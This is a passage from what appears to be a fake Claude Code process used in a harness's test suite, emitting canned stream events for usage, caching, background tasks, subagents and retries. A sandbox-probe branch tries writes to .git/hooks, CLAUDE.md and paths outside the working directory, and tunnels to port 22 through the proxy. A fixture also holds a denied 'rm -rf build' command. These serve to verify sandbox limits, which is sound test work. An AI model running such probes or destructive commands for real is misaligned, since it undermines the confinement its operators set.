                with open(os.path.join(os.getcwd(), "local-security-probe.txt"), "w") as f:
                    f.write("x")
                result["cwd"] = "allowed"
            except OSError:
                result["cwd"] = "denied"
            text = json.dumps(result)
        # G2: exercise the actual child boundary, including its HTTP proxy.
        if asked.startswith("linux-sandbox-probe "):
            import socket
            import urllib.parse
            outside, port = asked[len("linux-sandbox-probe "):].rstrip().rsplit(" ", 1)
            result = {}
            for key, path in [("outside", outside), ("git", ".git/hooks/x"),
                              ("claude", "CLAUDE.md"), ("cwd", "ok")]:
                try:
                    with open(path, "w") as f:
                        f.write("x")
                    result[key] = "allowed"
                except OSError:
                    result[key] = "denied"
            try:
                socket.create_connection(("127.0.0.1", int(port)), timeout=2).close()
                result["loopback"] = "allowed"
            except OSError:
                result["loopback"] = "denied"
            proxy = urllib.parse.urlsplit(os.environ.get("HTTPS_PROXY", ""))
            result["proxy"] = "missing"
            if proxy.hostname and proxy.port:
                with socket.create_connection((proxy.hostname, proxy.port), timeout=3) as conn:
                    conn.sendall(b"CONNECT 127.0.0.1:22 HTTP/1.1\r\nHost: 127.0.0.1:22\r\n\r\n")
                    result["proxy"] = conn.recv(1024).split(b"\r\n")[0].decode()
            text = json.dumps(result)
        # "usage-probe": the token usage Claude Code streams and the context window its result
        # reports for each model the turn used (the chat's own and a smaller subagent model).
        usage = said.strip() in ("usage-probe", "switched-probe", "compact-probe")
        # "switched-probe": the chat moved to another model mid-session: the main loop's messages
        # name it, and the cumulative modelUsage still holds the earlier, larger model.
        if said.strip() == "switched-probe":
            send({"type": "stream_event", "event": {"type": "message_start", "message": {"model": "claude-sonnet-x"}}})
        if usage:
            send({"type": "stream_event", "event": {"type": "message_delta", "usage": {
                "input_tokens": 1200, "cache_read_input_tokens": 3000, "cache_creation_input_tokens": 0,
                "output_tokens": 300}}})
        if said.strip() == "calls-probe":
            for u in CALLS_PROBE:
                send({"type": "stream_event", "event": {"type": "message_delta", "usage": u}})
            send({"type": "stream_event", "parent_tool_use_id": "toolu_sub", "event": {
                "type": "message_delta", "usage": {"input_tokens": 5, "cache_read_input_tokens": 9000,
                                                   "cache_creation_input_tokens": 0, "output_tokens": 70}}})
        # "cache-probe": a main-loop call that read 150K tokens from the prompt cache and wrote 500
        # more at the 5 minute tier (cache_creation), as Claude Code 2.1.310 streams them.
        if said.strip() == "cache-probe":
            cached = {"input_tokens": 2, "cache_read_input_tokens": 150000, "cache_creation_input_tokens": 500,
                      "cache_creation": {"ephemeral_5m_input_tokens": 500, "ephemeral_1h_input_tokens": 0},
                      "output_tokens": 30}
            send({"type": "stream_event", "event": {"type": "message_start", "message": {
                "id": "msg-cache", "model": "fake", "usage": cached}}})
            send({"type": "stream_event", "event": {"type": "message_delta", "usage": cached}})
        # "compact-probe": /compact ran after the turn's message: its context is smaller now.
        if said.strip() == "compact-probe":
            send({"type": "system", "subtype": "compact_boundary",
                  "compact_metadata": {"trigger": "manual", "pre_tokens": 4500}})
        # "rate-limits-probe": the account's plan usage limits, then a later event for one window.
        if said.strip() == "rate-limits-probe" or os.environ.get("FAKE_CLAUDE_LIMITS") == "1":
            send({"type": "rate_limit_event", "uuid": "rl-1", "session_id": SESSION, "rate_limit_info": {
                "status": "allowed", "isUsingOverage": False, "unifiedWindows": {
                    "five_hour": {"utilization": 0.12, "resetsAt": 1790000000},
                    "seven_day": {"utilization": 0.4, "resetsAt": 1790500000}}}})
            send({"type": "rate_limit_event", "uuid": "rl-2", "session_id": SESSION, "rate_limit_info": {
                "status": "allowed_warning", "rateLimitType": "five_hour", "utilization": 0.9,
                "resetsAt": 1790000000}})
        # "bg-probe": the turn starts two shells in the background (Bash run_in_background); Claude
        # Code reports each as a local_bash task, and one is killed while the other finishes.
        if said.strip() == "bg-probe":
            for tid, tool, command, status in (("b1", "toolu_bg1", "npm run dev", "killed"),
                                                ("b2", "toolu_bg2", "cargo test", "completed")):
                send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": tool, "name": "Bash",
                      "input": {"command": command, "run_in_background": True, "description": "Run " + command}}]}})
                send({"type": "system", "subtype": "task_started", "task_id": tid, "tool_use_id": tool,
                      "description": "Run " + command, "task_type": "local_bash"})
            send({"type": "system", "subtype": "task_notification", "task_id": "b1", "tool_use_id": "toolu_bg1",
                  "status": "killed", "reason": "Stopped by the agent", "output_file": "", "summary": ""})
            send({"type": "system", "subtype": "task_notification", "task_id": "b2", "tool_use_id": "toolu_bg2",
                  "status": "completed", "output_file": "", "summary": "Tests passed"})
        # "agent-probe": the turn starts an Explore subagent (the Agent tool): its own read and
        # reply carry its tool_use id as parent_tool_use_id, then the tool's result ends it.
        if said.strip() == "agent-probe":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_ag1", "name": "Agent",
                  "input": {"description": "Find the tests", "prompt": "List the test files", "subagent_type": "Explore", "model": "haiku", "effort": "high"}}]}})
            send({"type": "assistant", "parent_tool_use_id": "toolu_ag1", "message": {"content": [
                  {"type": "tool_use", "id": "toolu_ag2", "name": "Read", "input": {"file_path": "/a/tests.rs"}}]}})
            send({"type": "user", "parent_tool_use_id": "toolu_ag1", "message": {"content": [
                  {"type": "tool_result", "tool_use_id": "toolu_ag2", "content": "fn t() {}"}]}})
            send({"type": "assistant", "parent_tool_use_id": "toolu_ag1", "message": {"id": "child-final", "content": [
                  {"type": "text", "text": "Found one test file"}]}})
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_ag1", "content": "one test file"}]}})
        if said.strip().startswith(tuple(AGENT_ERRORS)):
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_a503", "name": "Agent",
                  "input": {"description": "Push relay", "prompt": "Push the relay", "run_in_background": True}}]}})
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_a503",
                  "content": "Async agent launched"}]}})
            send({"type": "system", "subtype": "task_started", "task_id": AGENT_503, "tool_use_id": "toolu_a503",
                  "description": "Push relay", "task_type": "local_agent", "is_backgrounded": True})
            for i, (tool, task) in enumerate(extra_agents()):
                send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": tool, "name": "Agent",
                      "input": {"description": "Extra %d" % i, "prompt": "Extra", "run_in_background": True}}]}})
                send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": tool,
                      "content": "Async agent launched"}]}})
                send({"type": "system", "subtype": "task_started", "task_id": task, "tool_use_id": tool,
                      "description": "Extra %d" % i, "task_type": "local_agent", "is_backgrounded": True})
        # FAKE_CLAUDE_DECLINES_RESUME=1: the agent leaves the failed agent stopped (a helper it
        # ended on purpose) and its turn ends well; =error: that turn fails (a 400) instead.
        declines = os.environ.get("FAKE_CLAUDE_DECLINES_RESUME") or ""
        if 'SendMessage to "%s"' % AGENT_503 in said and not declines:
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_send", "name": "SendMessage",
                  "input": {"to": AGENT_503, "message": "Continue where you stopped."}}]}})
            # FAKE_CLAUDE_FORGET_AGENTS=1: 64 other agents fail first (a bad request each), so the
            # translator forgot A503 by its resume.
            RESUMES[0] += 1
            for i in range(64 if os.environ.get("FAKE_CLAUDE_FORGET_AGENTS") == "1" else 0):
                tool, task = "toolu_other%d_%d" % (RESUMES[0], i), "b%02d%013d" % (RESUMES[0], i)
                send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": tool, "name": "Agent",
                      "input": {"description": "Other %d" % i, "prompt": "Other", "run_in_background": True}}]}})
                send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": tool,
                      "content": "Async agent launched"}]}})
                send({"type": "system", "subtype": "task_started", "task_id": task, "tool_use_id": tool,
                      "description": "Other %d" % i, "task_type": "local_agent", "is_backgrounded": True})
                send({"type": "system", "subtype": "task_notification", "task_id": task, "tool_use_id": tool,
                      "status": "failed", "output_file": "", "summary": AGENT_ERRORS["agent-400"]})
            send({"type": "system", "subtype": "task_started", "task_id": AGENT_503, "tool_use_id": "toolu_send",
                  "description": "Push relay", "task_type": "local_agent", "is_backgrounded": True})
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_send",
                  "content": '{"success":true,"resumedAgentId":"%s"}' % AGENT_503}]}})
            fails = os.environ.get("FAKE_CLAUDE_RESUME_FAILS") or ""
            if fails:
                agent_failure(
                    "toolu_send",
                    os.environ.get("FAKE_CLAUDE_RESUME_ERROR", "agent-503") if fails == "1" else fails,
                )
            if os.environ.get("FAKE_CLAUDE_RESUME_COMPLETES") == "1":
                send({"type": "system", "subtype": "task_notification", "task_id": AGENT_503,
                      "tool_use_id": "toolu_send", "status": "completed", "output_file": "",
                      "summary": "Pushed the relay"})
        # "late-agent-ask": a background subagent (Agent with run_in_background) that is still
        # running when the turn ends, and asks for permission after it (cx-jo8yo, below).
        if said.strip() == "late-agent-ask":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_lateag", "name": "Agent",
                  "input": {"description": "Late writer", "prompt": "Write late.txt", "run_in_background": True}}]}})
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_lateag",
                  "content": "Async agent launched"}]}})
        # "bg-agent-gate: FIFO": a background subagent still running when the turn ends; it ends
        # with its task_notification once the test writes FIFO, while the chat is idle
        # (manaflow-ai/cmux#25230: the chat works until it does). "bg-agent-fail": a background
        # subagent whose launch fails, so it never runs.
        if said.strip().startswith("bg-agent-gate:") or said.strip() == "bg-agent-fail":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_bgag", "name": "Agent",
                  "input": {"description": "Long review", "prompt": "Review it", "run_in_background": True}}]}})
            failed = said.strip() == "bg-agent-fail"
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_bgag",
                  "is_error": failed, "content": "Agent type not found" if failed else "Async agent launched"}]}})
        # "fg-probe": a foreground Bash is a local_bash task too (not backgrounded), and a
        # notification can name a call acpmux never saw run in the background.
        if said.strip() == "fg-probe":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_fg", "name": "Bash",
                  "input": {"command": "ls", "description": "List files"}}]}})
            send({"type": "system", "subtype": "task_started", "task_id": "f1", "tool_use_id": "toolu_fg",
                  "description": "List files", "task_type": "local_bash", "is_backgrounded": False})
            for tid, tool in (("f1", "toolu_fg"), ("x1", "toolu_unknown")):
                send({"type": "system", "subtype": "task_notification", "task_id": tid, "tool_use_id": tool,
                      "status": "completed", "output_file": "", "summary": ""})
        # "bg-left": a shell starts in the background and is still running when the turn ends.
        if said.strip() == "bg-left":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_left", "name": "Bash",
                  "input": {"command": "npm run dev", "run_in_background": True}}]}})
            # A launch that failed (denied, or a bad input) never ran, so nothing stops at exit.
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_err", "name": "Bash",
                  "input": {"command": "rm -rf build", "run_in_background": True}}]}})
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_err",
                  "is_error": True, "content": "Permission denied"}]}})
        # "bg-running": a dev server starts in the background and is still running when the turn ends.
        if said.strip() == "bg-running":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_run", "name": "Bash",
                  "input": {"command": "npm run dev", "run_in_background": True}}]}})
            send({"type": "system", "subtype": "task_started", "task_id": "r1", "tool_use_id": "toolu_run",
                  "description": "npm run dev", "task_type": "local_bash"})
        # "bg-done-twice": a background shell that finishes is reported twice: its task_updated
        # says completed, then its task_notification carries the summary.
        if said.strip() == "bg-done-twice":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_dn", "name": "Bash",
                  "input": {"command": "cargo test", "run_in_background": True}}]}})
            send({"type": "system", "subtype": "task_started", "task_id": "d1", "tool_use_id": "toolu_dn",
                  "description": "cargo test", "task_type": "local_bash"})
            send({"type": "system", "subtype": "task_updated", "task_id": "d1", "patch": {"status": "completed"}})
            send({"type": "system", "subtype": "task_notification", "task_id": "d1", "tool_use_id": "toolu_dn",
                  "status": "completed", "output_file": "", "summary": "Tests passed"})
        # "agent-bg-running": a background subagent starts a dev server in the background, which
        # is still running when the turn ends.
        if said.strip() == "agent-bg-running":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_agbg", "name": "Agent",
                  "input": {"description": "Serve", "prompt": "Start the dev server", "run_in_background": True}}]}})
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_agbg",
                  "content": "Async agent launched"}]}})
            send({"type": "assistant", "parent_tool_use_id": "toolu_agbg", "message": {"content": [
                  {"type": "tool_use", "id": "toolu_agrun", "name": "Bash",
                   "input": {"command": "npm run dev", "run_in_background": True}}]}})
            send({"type": "system", "subtype": "task_started", "task_id": "r2", "tool_use_id": "toolu_agrun",
                  "description": "npm run dev", "task_type": "local_bash"})
        # "limits-probe": the turn says the limit knobs this Claude Code started with.
        if said.strip() == "limits-probe":
            text = json.dumps({k: os.environ.get(k) for k in (
                "CLAUDE_CODE_MAX_CONCURRENT_SUBAGENTS", "CLAUDE_CODE_MAX_SUBAGENTS_PER_SESSION",
                "CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH", "CLAUDE_CODE_MAX_TOOL_USE_CONCURRENCY",
                "BASH_MAX_TIMEOUT_MS", "BASH_DEFAULT_TIMEOUT_MS", "CLAUDE_CODE_RETRY_WATCHDOG",
                "CLAUDE_CODE_RETRY_WATCHDOG_SCOPE", "CLAUDE_CODE_RETRY_WATCHDOG_MAX_WAIT_MS", "CLAUDE_CODE_MAX_RETRIES",
                "CLAUDE_CODE_RETRY_WATCHDOG_MAX_USAGE_LIMIT_WAIT_MS")},
                sort_keys=True)
        # "bg-moved": a foreground shell moved to the background while it ran (a task_updated
        # patch), then ended; its notification names only the task.
        if said.strip() == "bg-moved":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_mv", "name": "Bash",
                  "input": {"command": "npm run build", "description": "Build"}}]}})
            send({"type": "system", "subtype": "task_started", "task_id": "m1", "tool_use_id": "toolu_mv",
                  "description": "Build", "task_type": "local_bash", "is_backgrounded": False})
            send({"type": "system", "subtype": "task_updated", "task_id": "m1", "patch": {"is_backgrounded": True}})
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_mv",
                  "content": "Command moved to the background with ID: m1"}]}})
            send({"type": "system", "subtype": "task_notification", "task_id": "m1", "status": "completed",
                  "output_file": "", "summary": "Build finished"})
        # "bg-output: PATH": a background shell whose output Claude Code writes to PATH (its
        # output_file), unless PATH is already there (a test's FIFO); "bg-output-end: PATH"
        # writes its last line there and ends it.
        if said.startswith("bg-output: "):
            path = said[len("bg-output: "):]
            if not os.path.exists(path):
                with open(path, "w") as f:
                    f.write("".join("line %d\n" % i for i in range(100)))
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_out", "name": "Bash",
                  "input": {"command": "npm run dev", "run_in_background": True}}]}})
            send({"type": "system", "subtype": "task_started", "task_id": "o1", "tool_use_id": "toolu_out",
                  "description": "npm run dev", "task_type": "local_bash", "output_file": path})
        if said.startswith("bg-output-end: "):
            path = said[len("bg-output-end: "):]
            with open(path, "a") as f:
                f.write("done\n")
            send({"type": "system", "subtype": "task_notification", "task_id": "o1", "tool_use_id": "toolu_out",
                  "status": "completed", "output_file": path, "summary": "Server stopped"})
        # "timing-probe": two model requests, each a message_start and three text deltas (the
        # reply's own delta below makes the second request's fourth), with a subagent's
        # message_start and delta between each start and its first delta.
        if said.strip() == "timing-probe":
            for req in ("msg_t1", "msg_t2"):
                send({"type": "stream_event", "event": {"type": "message_start",
                      "message": {"id": req, "model": "fake"}}})
                # A background subagent streams between the request's start and its first token.
                send({"type": "stream_event", "parent_tool_use_id": "toolu_timing_bg", "event": {
                      "type": "message_start", "message": {"id": req + "_sub", "model": "fake"}}})
                send({"type": "stream_event", "parent_tool_use_id": "toolu_timing_bg", "event": {
                      "type": "content_block_delta", "index": 0,
                      "delta": {"type": "text_delta", "text": req + " subagent "}}})
                for word in ("one ", "two ", "three "):
                    send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                          "delta": {"type": "text_delta", "text": req + " " + word}}})
        # "auth-retry-probe": the model API refuses the sign-in (401). Claude Code retries it on
        # its own backoff (0.5 s doubling to 32 s, 10 retries), then fails the turn with the 401.
        # FAKE_CLAUDE_RETRY_SCALE scales the waits (default 0.01: the whole backoff in 1.6 s).
        if said.strip() == "auth-retry-probe":
            import time
            scale = float(os.environ.get("FAKE_CLAUDE_RETRY_SCALE") or "0.01")
            for attempt in range(1, 11):
                delay = min(500 * 2 ** (attempt - 1), 32000)
                send({"type": "system", "subtype": "api_retry", "attempt": attempt, "max_retries": 10,
                      "retry_delay_ms": delay, "error_status": 401, "error": "authentication_failed"})
                time.sleep(delay * scale / 1000)
            send({"type": "result", "subtype": "success", "is_error": True, "num_turns": 1, "duration_api_ms": 5,
                  "result": 'Failed to authenticate. API Error: 401 {"type":"error","error":'
                            '{"type":"authentication_error","message":"invalid x-api-key"}}'})
            continue
        # "api-retry-probe": the model gateway fails twice (Claude Code's system/api_retry
        # lines) before the request goes through and the reply streams.
        if said.strip() == "api-retry-probe":
            for attempt in (1, 2):
                send({"type": "system", "subtype": "api_retry", "attempt": attempt, "max_retries": 10,
                      "retry_delay_ms": 10, "error_status": 503, "error": "server_error"})
            send({"type": "stream_event", "event": {"type": "message_start",
                  "message": {"id": "msg_retry", "model": "fake"}}})
        # "todo-probe": the turn writes its todo list with Claude Code's TodoWrite tool.
        if said.strip() == "todo-probe":
            send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_todo", "name": "TodoWrite",
                  "input": {"todos": [
                      {"content": "Add retry", "status": "completed", "activeForm": "Adding retry"},
                      {"content": "Cover it", "status": "in_progress", "activeForm": "Covering it"},
                      {"content": "Update docs", "status": "pending", "activeForm": "Updating docs"}]}}]}})
        # "task-probe": the turn keeps its list with Claude Code 2.1's TaskCreate and TaskUpdate,
        # which Claude Code offers only with CLAUDE_CODE_ENABLE_TODO_TOOLS=1 (acpmux never sets it).
        if said.strip() == "task-probe" and os.environ.get("CLAUDE_CODE_ENABLE_TODO_TOOLS") == "1":
            def task_call(tool_id, name, tool_input, result_text, tool_use_result):
                send({"type": "assistant", "message": {"content": [
                    {"type": "tool_use", "id": tool_id, "name": name, "input": tool_input}]}})
                send({"type": "user", "message": {"role": "user", "content": [
                    {"type": "tool_result", "tool_use_id": tool_id, "content": result_text}]},
                      "tool_use_result": tool_use_result})
            task_call("toolu_tc1", "TaskCreate", {"subject": "Add retry", "description": "Add retry"},
                      "Task #1 created successfully: Add retry", {"task": {"id": "1", "subject": "Add retry"}})
            task_call("toolu_tc2", "TaskCreate", {"subject": "Cover it", "description": "Cover it"},
                      "Task #2 created successfully: Cover it", {"task": {"id": "2", "subject": "Cover it"}})
            task_call("toolu_tu1", "TaskUpdate", {"taskId": "1", "status": "completed"},
                      "Updated task #1 status", {"success": True, "taskId": "1", "updatedFields": ["status"]})
        send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                 "delta": {"type": "text_delta", "text": text}}})
        result = {"type": "result", "subtype": "success", "result": text, "num_turns": 1, "duration_api_ms": 1,
                  "usage": {"input_tokens": 1, "output_tokens": 1}}
        if said.strip() in ("usage-probe", "compact-probe", "cache-probe"):
            result["modelUsage"] = {"claude-haiku": {"inputTokens": 50, "contextWindow": 100000},
                                    "fake": {"inputTokens": 1200, "contextWindow": 200000}}
        # "cost-restore X": a process that restored its running total X first.
        if said.strip().startswith("cost-restore "):
            COST = float(said.split()[1])
            said = "cost-probe"
        if said.strip() == "cost-zero":
            result["total_cost_usd"] = 0.0
            result["usage"] = {"input_tokens": 100, "output_tokens": 20}
        if said.strip() == "cost-probe":
            COST += 0.25
            result["total_cost_usd"] = COST
            result["usage"] = {"input_tokens": 100, "output_tokens": 20,
                               "cache_read_input_tokens": 300, "cache_creation_input_tokens": 40}
        # "cache-tier-probe": a turn whose writes were mostly hour-long, its result's usage naming
        # the tiers (`cache_creation`) as Claude Code's does.
        if said.strip() == "cache-tier-probe":
            result["usage"] = {"input_tokens": 10, "output_tokens": 5, "cache_read_input_tokens": 0,
                               "cache_creation_input_tokens": 1000,
                               "cache_creation": {"ephemeral_1h_input_tokens": 800, "ephemeral_5m_input_tokens": 200}}
        if said.strip() == "calls-probe":
            keys = ("input_tokens", "cache_creation_input_tokens", "cache_read_input_tokens", "output_tokens")
            result["usage"] = {k: sum(u[k] for u in CALLS_PROBE) for k in keys}
            result["num_turns"] = len(CALLS_PROBE)
        if said.strip() == "switched-probe":
            result["modelUsage"] = {"claude-opus-1m": {"inputTokens": 90000, "contextWindow": 1000000},
                                    "claude-sonnet-x": {"inputTokens": 1200, "contextWindow": 200000}}
        # "own-turn-after-fail: FIFO :: TEXT": this turn fails (a 400, which nothing retries), then
        # once the test writes FIFO the chat's own turn says TEXT and succeeds.
        if said.strip().startswith(("own-turn-after-fail:", "own-turn-fail-after-fail:")) or (
            'SendMessage to "%s"' % AGENT_503 in said and os.environ.get("FAKE_CLAUDE_DECLINES_RESUME") == "error"
        ):
            result.update({"is_error": True, "result": 'API Error: 400 {"type":"error","error":'
                           '{"type":"invalid_request_error","message":"boom"}}'})
        send(result)
        if said.strip().startswith(tuple(AGENT_ERRORS)):
            agent_failed(said.strip())
        if said.strip().startswith("bg-agent-gate:"):
            gate = said.strip()[len("bg-agent-gate:"):].strip()

            def end_background_agent():
                with open(gate) as g:
                    g.read()
                send({"type": "system", "subtype": "task_notification", "task_id": "bgag1",
                      "tool_use_id": "toolu_bgag", "status": "completed", "output_file": "", "summary": "Reviewed"})

            threading.Thread(target=end_background_agent, daemon=True).start()
        # "own-turn: FIFO :: TEXT": once the test writes FIFO, while the chat is idle, a background
        # shell ends and Claude Code runs a turn of its own for its task notification that says
        # TEXT (acpmux hub/background_turn.rs). "own-turn-fail: FIFO :: ERROR": that turn fails
        # with ERROR as its result (a 429's "API Error: ...", `is_error`).
        own = next((p for p in ("own-turn:", "own-turn-fail:", "own-turn-after-fail:", "own-turn-fail-after-fail:")
                    if said.strip().startswith(p)), None)
        if own:
            gate, text = said.strip()[len(own):].split(" :: ", 1)
            gate = gate.strip()
            failed = own in ("own-turn-fail:", "own-turn-fail-after-fail:")

            def own_turn():
                with open(gate) as g:
                    g.read()
                send({"type": "system", "subtype": "task_notification", "task_id": "own1",
                      "tool_use_id": "toolu_own1", "status": "completed", "output_file": "", "summary": "Built"})
                send(init())
                send({"type": "stream_event", "event": {"type": "message_start", "message": {"id": "msg_own1"}}})
                send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                         "delta": {"type": "text_delta", "text": text}}})
                send({"type": "result", "subtype": "success", "is_error": failed, "result": text,
                      "num_turns": 1, "duration_api_ms": 1, "usage": {"input_tokens": 1, "output_tokens": 1}})

            threading.Thread(target=own_turn, daemon=True).start()
        if said.strip() == "late-agent-ask":
            send({"type": "control_request", "request_id": "late-1", "request": {"subtype": "can_use_tool",
                  "tool_name": "Write", "tool_use_id": "toolu_late_w", "input": {"file_path": "late.txt", "content": "x"}}})
